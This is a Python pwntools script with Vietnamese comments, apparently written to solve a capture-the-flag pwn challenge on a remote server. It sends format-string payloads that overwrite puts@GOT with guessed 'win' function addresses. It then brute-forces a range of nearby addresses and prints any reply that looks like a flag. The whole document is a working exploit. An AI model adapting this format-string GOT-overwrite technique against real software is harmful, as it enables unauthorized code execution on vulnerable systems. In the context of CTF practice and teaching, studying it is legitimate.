from pwn import *

context.arch = 'amd64'
# Tắt log để màn hình sạch sẽ
context.log_level = 'error'

host = 'nc.umbccd.net'
port = 8925
offset = 6
puts_got = 0x404000

# Danh sách các địa chỉ win khả nghi (dựa trên các bài trước và độ lệch)
# 0x4011a6 (win bài trước), 0x401186 (local-0x90), 0x401216 (local)
test_wins = [0x4011a6, 0x401186, 0x401216, 0x4011b6, 0x401196]

def try_exploit(win_addr):
    print(f"[*] Đang thử win_addr: {hex(win_addr)}...")
    try:
        io = remote(host, port, timeout=2)
        
        # Tạo payload ghi đè puts@GOT
        payload = fmtstr_payload(offset, {puts_got: win_addr})
        io.sendline(payload)
        
        # Đợi một chút để server xử lý và gửi flag
        # Chúng ta dùng recvall với timeout ngắn để lấy sạch dữ liệu
        data = io.recvall(timeout=3)
        
        if len(data) > 0:
            # Nếu nhận được nhiều hơn lượng khoảng trắng thông thường, 
            # có khả năng đó là flag
            if b"Dawg" in data or b"CTF" in data or b"{" in data:
                print("\n" + "!"*50)
                print(f"THÀNH CÔNG VỚI ĐỊA CHỈ: {hex(win_addr)}")
                print(data.decode(errors='ignore'))
                print("!"*50)
                return True
            else:
                print(f"    [+] Nhận được {len(data)} bytes nhưng không thấy flag.")
        
        io.close()
    except Exception as e:
        print(f"    [-] Lỗi: {e}")
    return False

print("Bắt đầu quét địa chỉ win trên server...")
for w in test_wins:
    if try_exploit(w):
        break

# Nếu vẫn chưa ra, thử quét rộng hơn một chút quanh 0x4011a6
print("\n[*] Thử quét rộng quanh vùng 0x4011a0...")
for i in range(-16, 17, 1): # Thử lệch +- 16 byte
    w = 0x4011a6 + i
    if w in test_wins: continue
    if try_exploit(w):
        break